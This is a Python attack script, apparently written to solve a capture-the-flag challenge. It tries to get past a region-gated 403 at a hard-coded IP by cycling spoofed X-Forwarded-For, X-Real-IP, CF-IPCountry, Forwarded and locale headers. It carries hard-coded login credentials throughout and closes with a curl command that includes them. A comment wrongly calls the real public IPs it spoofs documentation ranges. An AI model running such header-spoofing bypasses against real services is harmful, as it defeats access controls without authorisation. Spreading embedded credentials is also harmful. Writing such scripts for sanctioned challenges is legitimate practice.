#!/usr/bin/env python3
"""
Try to get past the 403 on /status/eu-region/.

The path name screams "region gate". Servers commonly decide region from
headers a proxy would set: X-Forwarded-For, X-Real-IP, CF-IPCountry,
Accept-Language, etc. We replay the request with a spread of EU-looking header
combinations and report any 200 + any flag in body or headers.

Usage:
    python3 region_probe.py
"""
import re
import requests

URL = "http://54.214.7.161/status/eu-region/"
AUTH = ("hiroki.takaya", "6367271b9230ea306837")
FLAG = re.compile(r"VISUALPING\{[0-9a-fA-F]{16}\}")

# A few EU IPs (documentation/example ranges are fine as spoof values here).
EU_IPS = ["91.198.174.192",   # (Amsterdam)
          "212.58.244.20",    # (UK)
          "185.60.216.35",    # (Dublin)
          "88.198.0.1"]       # (Germany)

BASE_HEADERS = [
    {},  # control
    {"Accept-Language": "de-DE,de;q=0.9"},
    {"Accept-Language": "fr-FR,fr;q=0.9"},
    {"CF-IPCountry": "DE"},
    {"CF-IPCountry": "FR"},
    {"X-Country": "DE"},
    {"X-Region": "eu"},
    {"X-Forwarded-Country": "DE"},
]


def attempt(headers, label, found):
    try:
        r = requests.get(URL, auth=AUTH, headers=headers, timeout=15)
    except requests.RequestException as e:
        print(f"  ERR {label}: {e}")
        return
    flags = FLAG.findall(r.text)
    hdr_blob = "\n".join(f"{k}: {v}" for k, v in r.headers.items())
    flags += FLAG.findall(hdr_blob)
    tag = "  ***" if (r.status_code == 200 or flags) else "     "
    print(f"{tag} [{r.status_code}] {label}  ({len(r.content)}B)")
    for f in flags:
        found.add(f)
        print(f"        FLAG: {f}")
    # If we broke through, dump the body so you can read any hint/flag.
    if r.status_code == 200:
        print("        --- body (first 800 chars) ---")
        print("        " + r.text[:800].replace("\n", "\n        "))


def main():
    found = set()
    # 1) plain header variants
    for h in BASE_HEADERS:
        label = "plain" if not h else ",".join(f"{k}={v}" for k, v in h.items())
        attempt(h, label, found)
    # 2) each EU IP via X-Forwarded-For / X-Real-IP, plus German locale
    for ip in EU_IPS:
        for hname in ("X-Forwarded-For", "X-Real-IP", "X-Client-IP",
                      "X-Originating-IP", "Forwarded"):
            val = f"for={ip}" if hname == "Forwarded" else ip
            h = {hname: val, "Accept-Language": "de-DE,de;q=0.9"}
            attempt(h, f"{hname}={ip}", found)

    print("\n" + "=" * 60)
    if found:
        print(f"FLAGS found: {len(found)}")
        for f in sorted(found):
            print("  " + f)
    else:
        print("Still 403 everywhere. Read the raw response + headers manually:")
        print("  curl -v -u hiroki.takaya:6367271b9230ea306837 " + URL)


if __name__ == "__main__":
    main()